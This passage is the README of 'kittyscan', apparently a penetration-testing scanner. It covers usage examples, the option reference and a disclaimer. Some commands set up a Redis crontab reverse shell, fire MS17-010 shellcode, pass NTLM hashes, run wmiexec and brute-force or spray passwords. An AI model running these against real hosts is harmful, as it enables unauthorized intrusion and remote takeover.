* **v1.4 SYN engine**: six-platform builds (win/linux × amd64/386/arm64) with `CGO=0` plus clean `go vet`; side-by-side parity on the same targets (gateway + public 223.5.5.5 across open/closed/filtered/routed cases) — SYN and connect agreed 6/6 with zero false negatives and zero false positives; gateway ports 1-2000: SYN ~5.6s vs connect ~55.9s (~10x); public 112.28.218.37:1-10000 auto-tier **3/3 clean runs** (554/4367/8000) with the rate ladder 3000pps missing 1-2 per run → 1000pps 2/3 → 500pps 3/3; LAN 1000 ports in 3.06s

## 3.5 Known limitations

* With `-br N>1`, plugins that report `[vul]` inside a connection may print duplicates when several workers succeed; **use `-br 1` for Redis**
* The WinRM canary leaves one failed login of a non-existent account in the target's security log (the cost of a false-positive-proof design)
* `-noredis` only skips the write action; unauthorized detection and brute force still run
* **v1.3 identify-driven semantics**: when identification fails and the port is not in the fallback table (a non-standard port), **no plugin is dispatched for that port** — inherent to "identification first" (the fallback table only keeps one standard port per covered service plus the full set for probe-less services); targets that accept the connection but have their payload dropped by a firewall are silently half-open with no response feature, so being unidentifiable is correct behavior

# 4. Instructions

Getting started:

```
kittyscan.exe -h 192.168.1.1/24   (all modules by default)
kittyscan.exe -h 192.168.1.1/16
```

Advanced:

```
kittyscan.exe -h 192.168.1.1/24 -np -no -nopoc   (skip alive detection, no output file, skip web poc)
kittyscan.exe -h 192.168.1.1/24 -rf id_rsa.pub   (Redis write public key)
kittyscan.exe -h 192.168.1.1/24 -rs 192.168.1.1:6666 (Redis crontab reverse shell)
kittyscan.exe -h 192.168.1.1/24 -c whoami        (execute ssh command after brute success)
kittyscan.exe -h 192.168.1.1/24 -m ssh -p 2222   (module + port)
kittyscan.exe -h 192.168.1.1/24 -pwdf pwd.txt -userf users.txt (load username/password files)
kittyscan.exe -h 192.168.1.1/24 -o /tmp/1.txt    (output path, current dir by default)
kittyscan.exe -h 192.168.1.1/8                   (gateway + a few random IPs of each /24)
kittyscan.exe -h 192.168.1.1/24 -m smb -pwd password (smb password spray)
kittyscan.exe -h 192.168.1.1/24 -m ms17010       (module)
kittyscan.exe -hf ip.txt                          (import targets from file)
kittyscan.exe -u http://baidu.com -proxy 8080     (single url + http proxy http://127.0.0.1:8080)
kittyscan.exe -h 192.168.1.1/24 -proxy socks5://127.0.0.1:1080 (global proxy: every TCP dial and web/poc request)
kittyscan.exe -h 192.168.1.1/24 -nobr -nopoc     (no brute force, no web poc, less traffic)
kittyscan.exe -h 192.168.1.1/24 -pa 3389         (add 3389->rdp scan to defaults)
kittyscan.exe -h 192.168.1.1/24 -m ms17010 -sc add (built-in shellcode, dedicated tools recommended)
kittyscan.exe -h 192.168.1.1/24 -m smb2 -user admin -hash xxxxx (pth hash collision, xxxx:ntlmhash)
kittyscan.exe -h 192.168.1.1/24 -m wmiexec -user admin -pwd password -c xxxxx (wmiexec)
kittyscan.exe -m finger -h 192.168.1.1/24 -p 80,443,8080 (fingerprints only: port scan then web fingerprints)
kittyscan.exe -m fingeronly -h 192.168.1.1       (fingerprints only: skip port scan)
kittyscan.exe -u http://192.168.1.1:8080 -m finger (single URL fingerprint)
kittyscan.exe -h 192.168.1.1/24              (SYN half-open by default, auto-falls back to Connect)
kittyscan.exe -h 192.168.1.1/24 -tcp          (force TCP connect mode)
kittyscan.exe -h 192.168.1.1/24 -br 8            (per-host brute threads, all brute modules)
kittyscan.exe -h 192.168.1.0/24 -nodns           (disable DnsLog blind detection)
```

Compile:

```powershell
# Windows
go build -ldflags="-s -w" -trimpath -o kittyscan.exe main.go

# Cross-compile for Linux (note: _linux files are excluded from Windows builds,
# so cross-compilation is the only way to catch errors in them)
$env:GOOS="linux"; $env:GOARCH="amd64"; go build -trimpath -o kittyscan main.go

# One-shot multi-platform build (UPX compression optional, skipped if upx is absent)
python build.py
```

Full parameters (same as running `kittyscan.exe -help`; English version via `-hen`):

```
--------------------------------------
Usage: kittyscan.exe [options]
       (-hen shows this English help, -help shows Chinese help)

Target:
  -h  string   Target IP/domain/CIDR
                e.g.: -h 192.168.1.1
                e.g.: -h 192.168.1.0/24
                e.g.: -h 192.168.1.1,192.168.1.2
  -hn string   Exclude hosts from scan
                e.g.: -hn 192.168.1.1/24
  -hf string   Host file for batch scan
                e.g.: -hf ip.txt

Live Check:
  -np          Skip alive detection, scan ports directly
  -ping        Use ping instead of ICMP for alive detection

Ports:
  -p  string   Ports to scan (default: 186 common ports, 352 with web ports merged)
                e.g.: -p 22
                e.g.: -p 1-65535
                e.g.: -p 22,80,3306
  -pa string   Add ports to defaults
                e.g.: -pa 3389
  -pn string   Exclude ports
                e.g.: -pn 445
  -portf string  Port file
                e.g.: -portf ports.txt

Scan Type:
  -m  string   Scan type (default: all)
                e.g.: -m all / -m ssh / -m redis / -m web
                e.g.: -m finger (fingerprint only, no poc/brute)
                e.g.: -m fingeronly (same, skip port scan)
                e.g.: -m portscan / -m icmp / -m ms17010

Web Scan:
  -u  string   Direct URL
                e.g.: -u http://192.168.1.1:8080
  -uf string   URL file
                e.g.: -uf urls.txt
  -pocname string  Filter POCs by name
                e.g.: -pocname weblogic
  -pocpath string  Custom POC directory
                e.g.: -pocpath /path/to/pocs
  -full        Force full POC scan on every URL (skip fingerprint filtering; shiro all keys)
  -dns         DnsLog blind detection (default: enabled)
  -nodns       Disable DnsLog detection
  -no302base   Disable redirect-derived extra POC bases (default: enabled)
                Always scanned: original root + the original URL's own directory (.../app/dev/api/login.html -> http://h/ and http://h/app/dev/api/)
                When enabled also adds: same-host jump subdir prefix + cross-host new root (disabled = only the two above)
  -ceye-key string  Override ceye API key for reverse connection (empty = built-in default)
                e.g.: -ceye-key 0123456789abcdef0123456789abcdef
  -ceye-domain string  Override ceye subdomain for reverse connection (empty = built-in default)
                e.g.: -ceye-domain abc.ceye.io
  -nopoc       Skip web vuln scan (ports/service detection only)
  -cookie string  Set cookie
                e.g.: -cookie rememberMe=login
  -proxy string   Set proxy (scope depends on scheme; former -socks5 merged into this flag)
                http://   -> HTTP(Web/POC) egress only; port scan/brute TCP traffic stays direct
                socks5:// -> global proxy; all TCP dials (ports/services/brute) and web/poc requests go through it (ICMP probe auto-disabled)
                e.g.: -proxy http://127.0.0.1:8080
                e.g.: -proxy socks5://127.0.0.1:1080
                e.g.: -proxy 127.0.0.1:8080    (default HTTP)
                e.g.: -proxy 8080              (default 127.0.0.1)
                e.g.: -proxy 1                 (Burp default, http only)
                e.g.: -proxy 2                 (SOCKS5 default, global)
  -num int     POC concurrency (default: 20)
                e.g.: -num 50

Brute Force:
  -user string   Username
                e.g.: -user admin
  -pwd  string   Password
                e.g.: -pwd 123456
  -userf string  Username file
                e.g.: -userf user.txt
  -pwdf string   Password file
                e.g.: -pwdf pass.txt
  -usera string  Add usernames to defaults
                e.g.: -usera testuser
  -pwda string   Add passwords to defaults
                e.g.: -pwda P@ssw0rt1
  -nobr        Skip brute force (vuln detection still runs)

Special:
  -c  string   SSH/WmiExec command
                e.g.: -c whoami
  -sshkey string  SSH key file
                e.g.: -sshkey id_rsa
  -domain string  SMB domain
                e.g.: -domain WORKGROUP
  -sc  string   MS17-010 shellcode
                e.g.: -sc add
  -hash string   SMB NTLM Hash
                e.g.: -hash aad3b435b51404eeaad3b435b51404ee
  -rf  string   Redis write SSH pubkey
                e.g.: -rf id_rsa.pub
  -rs  string   Redis write crontab reverse shell
                e.g.: -rs 192.168.1.1:6666
  -path string  Fcgi/SMB remote file path
                e.g.: -path /www/wwwroot/index.php
  -noredis     Skip redis unauthorized test
  -wmi         Try WMI exec when port 135 is found
  -syn         SYN scan (enabled by default now; kept for compatibility, requires admin/root)
  -tcp         Force TCP connect scan (skip the SYN engine)
  -synrate int SYN engine rate limit in pkt/s (0=auto: 3000 on-link / 500 via gateway, negative=unlimited)

Performance:
  -t  int       Threads (default: 100)
                e.g.: -t 500
  -time int     Timeout seconds (default: 3)
                e.g.: -time 5
  -wt  int      Web timeout seconds (default: 5)
                e.g.: -wt 10
  -br  int      Per-host brute threads (default: 1 = serial, effective for all brute modules)
                e.g.: -br 5
  -num int      POC concurrency (default: 20)
                e.g.: -num 50
  -tls int      TLS min version (default: 10)
                e.g.: -tls 12   (more secure)
                e.g.: -tls 13   (latest)
  -maxconns int Max connections per host (default: 10)
                e.g.: -maxconns 20
  -nodelay     Disable random scan delay (enabled by default)
                Web delay 100-300ms, Brute delay 50-100ms

Output:
  -o  string    Output file (default: output.txt)
                e.g.: -o output.txt
  -no           Do not save to file
  -json         JSON format output
  -silent       Silent mode
  -nocolor      Disable colored output
  -top int      Show live hosts TOP count (default: 10)
                e.g.: -top 20
  -debug int    Progress log interval (default: 60)
                e.g.: -debug 30

Examples:
  kittyscan.exe -h 192.168.1.0/24
  kittyscan.exe -h 192.168.1.1 -m ssh -t 100
  kittyscan.exe -hf ip.txt -p 22,3306,6379
  kittyscan.exe -u http://192.168.1.1:8080 -pocname struts2
  kittyscan.exe -h 192.168.1.0/24 -m ssh -user admin -pwdf pass.txt
  kittyscan.exe -h 192.168.1.0/24 -nodns         Disable DnsLog
```

# 5. Demo

Build script screenshot
![](image/1.png)

Alive detection screenshot
![](image/2.png)

Vulnerability scan screenshot
![](image/3.png)

# 6. Disclaimer

This tool is only for **legally authorized** enterprise security construction activities. If you need to test the usability of this tool, please build a target machine environment by yourself.

In order to avoid being used maliciously, all pocs included in this project are theoretical judgments of vulnerabilities, there is no process of exploiting vulnerabilities, and no real attacks and exploits will be launched on the target.

When using this tool for detection, you should ensure that the behavior complies with local laws and regulations, and you have obtained sufficient authorization. **Do not scan unauthorized targets**.

If you have any illegal acts during the use of this tool, you shall bear the corresponding consequences by yourself, and we will not bear any legal and joint liability.

Before installing and using this tool, please **be sure to carefully read and fully understand the content of each clause**. Restrictions, exemption clauses or other clauses involving your major rights and interests may remind you to pay attention in the form of bold, underline, etc.
Unless you have fully read, fully understood and accepted all the terms of this agreement, please do not install and use this tool. Your use behavior or your acceptance of this agreement in any other express or implied way shall be deemed to have read and agreed to be bound by this agreement.

[url-doczh]: README.md
